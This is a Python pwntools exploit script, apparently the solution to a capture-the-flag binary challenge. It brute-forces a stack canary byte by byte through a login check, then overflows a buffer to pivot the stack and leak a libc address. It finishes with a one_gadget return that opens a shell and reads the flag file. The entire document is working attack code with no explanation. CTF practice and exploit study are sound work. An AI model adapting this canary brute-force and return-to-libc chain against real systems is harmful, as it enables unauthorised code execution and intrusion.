from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./chall_patched"
context.binary = exe = ELF(_path, checksec=False)
libc = ELF("./libc.so.6", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return exe.process()

def p(_data, _arch = 64, endian = 'little'):
    switcher = {
        64: p64(_data & 0xffffffffffffffff, endian),
        32: p32(_data & 0xffffffff, endian),
        16: p16(_data & 0xffff, endian),
        8:  p8(_data & 0xff, endian)
    }
    return switcher[_arch]

chall = conn()

def sl(_data):
    chall.sendline(_data)

def sla(rgx, _data):
    chall.sendlineafter(rgx, _data)

def sa(rgx, _data):
    chall.sendafter(rgx, _data)

def check():
    chall.interactive()
    exit()

def login(pw):
    sla(b'choice: ', b'1')
    sa(b"password:", pw)

def change(pw):
    sla(b'choice: ', b'2')
    sla(b"input:", pw)

def _exit():
    sla(b'choice: ', b'3')

def guessing(start_byte):
    result = start_byte
    for i in range(7):
        for b in range(1, 0x100):
            guess = result | (b << (8 * (i + 1)))
            login(p(guess))
            chall.recvline()
            if b'Login successfully!' in chall.recvline():
                result = guess
                log.success(f"Found byte: {b:02x}, Canary: {result:016x}")
                break
    return result

def main():
    canary = (guessing(0xff) >> 8) << 8
    log.info(f"Canary: {hex(canary)}")
    payload = b'A' * 0x10
    payload += p(0) * (0x28 >> 3) + p(canary) + p(0x404110)
    payload += p(0x4013DF)
    change(payload)
    _exit()
    libc.address = (guessing(0xa0) & 0xffffffffffff) - 0x21b6a0
    log.info(f"Libc: {hex(libc.address)}")
    one_gadget = libc.address + 0xebd43
    payload = b'\x00' * 0x10
    payload += p(0) * (0x28 >> 3) + p(canary) + p(0x404800)
    payload += p(one_gadget)
    change(payload)
    _exit()
    sl(b'cat flag.txt')
    check()

if __name__ == "__main__":
    main()
